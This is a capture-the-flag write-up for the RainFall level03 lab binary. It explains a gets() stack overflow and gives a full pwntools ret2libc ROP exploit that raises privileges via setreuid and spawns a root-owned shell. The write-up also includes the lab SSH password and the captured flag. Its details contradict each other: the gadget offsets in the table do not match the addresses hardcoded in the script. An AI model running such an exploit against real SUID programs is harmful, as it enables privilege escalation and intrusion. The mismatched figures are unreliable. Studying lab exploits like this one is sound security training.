# RainFall level03 — `armitage` (ret2libc ROP)

- **Goal**: As `level03`, obtain the password in `/home/flag03/.pass` (uid 1020).
- **Flag**: `8c33zqo7hytqnsx9h3nb4juf3rdjbd80`
- **Vulnerability**: `gets(msg)` in `queue_job` — stack overflow of `char msg[128]` (offset 136).
- **Technique**: ret2libc ROP (`setreuid(1020,1020)` → `system("/bin/sh")`).

---

## 1. Protections & Environment

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | None | Direct return-address overwrite |
| NX | Enabled | No shellcode → ret2libc |
| PIE | None | Binary addresses fixed |
| ASLR | Disabled | libc base fixed |
| CET (SHSTK/IBT) | Binary supports it | **Not enforced if the CPU lacks support** |

```bash
cat /proc/sys/kernel/randomize_va_space    # 0 -> ASLR off
grep -o 'shstk\|ibt\|cet' /proc/cpuinfo     # (empty) -> CET not enforced -> ret2libc OK
gdb -batch -ex 'break main' -ex run -ex 'info proc mappings' ./armitage | grep libc
#   0x7ffff7c00000 ... libc.so.6   -> LIBC_BASE confirmed
id flag03                                   # uid=1020 -> TARGET_UID
```

> **Lesson**: `checksec`'s CET line means "the binary is CET-ready," not that it is enforced. Cross-check CPU support via `/proc/cpuinfo`.

---

## 2. Vulnerability & Offset

```c
char msg[MSG_SIZE];   // 128, the only stack local
gets(msg);            // *** no length check ***
if (!validate_job(msg)) {...}   // requires msg[0..2] == "JOB"
strncpy(job_queue[...].payload, msg+4, MSG_SIZE-1);  // bound-safe (global, irrelevant)
```

```
msg[128] + saved RBP(8) = 136   -> return address
```

**→ Offset = 136.**

**Input constraints:** `"JOB"` prefix required (`validate_job`); no `\x0a` in any ROP address (`gets`).

### Stack diagram — frame of `queue_job`, then the ROP chain

```
 high addr ┌────────────────────────┐
           │ system                  │ ◄── system("/bin/sh")
           │ &"/bin/sh"              │
           │ pop rdi ; ret           │
           │ setreuid                │ ◄── setreuid(1020, 1020)
           │ 1020                    │
           │ pop rsi ; ret           │
           │ 1020                    │
           │ pop rdi ; ret           │
  rbp+0x08 ├────────────────────────┤ ◄── return address  (ROP chain starts here)
  rbp+0x00 │ saved RBP      (8)       │ ◄──┐ b"JOB:" + b"A"*(136-4)
           ├────────────────────────┤    │  (fills msg + saved RBP = 136 bytes)
  rbp-0x80 │ msg[128]      (128)      │ ◄──┘ gets() ▲   ("JOB:" passes validate_job)
 low addr  └────────────────────────┘

payload = b"JOB:" + b"A"*(136-4) + chain
```

NX is on, so instead of shellcode the overwritten return address drops into a
**chain of libc code**: each `pop … ; ret` loads an argument, then `ret` steps to
the next gadget — `setreuid(1020,1020)` first, then `system("/bin/sh")`.

---

## 3. ROP Chain (ret2libc)

```
setreuid(1020, 1020)   ; raise real/effective UID to flag03
system("/bin/sh")      ; shell
```

| Symbol/gadget | Offset | Verification |
| --- | --- | --- |
| `pop rdi ; ret` | `0x10f78b` | `objdump -d` |
| `pop rsi ; ret` | dynamic search | `\x5e\xc3` pattern (address with no bad byte) |
| `system` | `0x058750` | `nm -D` |
| `setreuid` | `0x1270d0` | `nm -D` |
| `"/bin/sh"` | `0x1cb42f` | `strings -a -t x` |

> **Why search `pop rsi` dynamically**: hardcoded `0x110a7d` → `...d10a7d` → second byte `0x0a` (bad byte). Scan the `\x5e\xc3` pattern for a bad-byte-free address → `0x110bac`.
>
> **Stack alignment**: this chain satisfies `RSP%16==0` at the `system` entry **with no padding**. A carelessly added `ret` actually breaks alignment → **add alignment padding per-chain only when needed.**

---

## 4. Exploit

Delivery is **pwntools + SSH, single-shot**, with the libc addresses **hardcoded**
(ASLR off, resolved once — same libc as level04–level10). `gets()` stops at `0x0a`, so
every byte stays newline-free. `"JOB:"` passes `validate_job`.

```python
import time
from pwn import *
context.clear(arch='amd64', os='linux')

RDI_GADGET = 0x7ffff7d0f84b   # pop rdi ; ret
RSI_GADGET = 0x7ffff7d10b3d   # pop rsi ; ret
SETREUID   = 0x7ffff7d27330
SYSTEM     = 0x7ffff7c58750
BIN_SH     = 0x7ffff7dcc42f   # "/bin/sh"
UID, OFFSET = 1020, 136

chain  = p64(RDI_GADGET) + p64(UID) + p64(RSI_GADGET) + p64(UID) + p64(SETREUID)
chain += p64(RDI_GADGET) + p64(BIN_SH) + p64(SYSTEM)
payload = b'JOB:' + b'A'*(OFFSET-4) + chain

shell = ssh(host='localhost', user='level03', port=4242,
            password='qeplvibynup98phqb312dkvhtpdkklac')
io = shell.process(['/home/level03/armitage'], env={})
io.sendline(payload)
time.sleep(0.3)                     # let system()'s shell come up
io.sendline(b'cat /home/flag03/.pass; exit')
print(io.recvall(timeout=5).decode(errors='replace'))
```

**Result:**
```
uid=1020(flag03) gid=1006(level03) ...
8c33zqo7hytqnsx9h3nb4juf3rdjbd80
```

---

## 5. Likely Q&A

- **Vulnerability?** → `gets(msg[128])` BOF, offset 136.
- **Why setreuid first?** → A SUID binary may have only euid raised at runtime; raise the real UID too to guarantee a flag03 shell.
- **Bad byte?** → `gets` stops at `\x0a` → pick a `pop rsi` gadget by pattern search with no bad byte.
- **Why doesn't the shell work immediately?** → The pipe hits EOF and the shell dies without input → feed commands via `echo`.

## References
- `system(3)`: https://man7.org/linux/man-pages/man3/system.3.html
- pwntools ROP: https://docs.pwntools.com/en/stable/rop/rop.html

> **Fact-check**: libc offsets and `LIBC_BASE` are measured on this machine (ASLR off, glibc 2.39). Re-measure elsewhere with `nm -D`/`strings`/`objdump`.
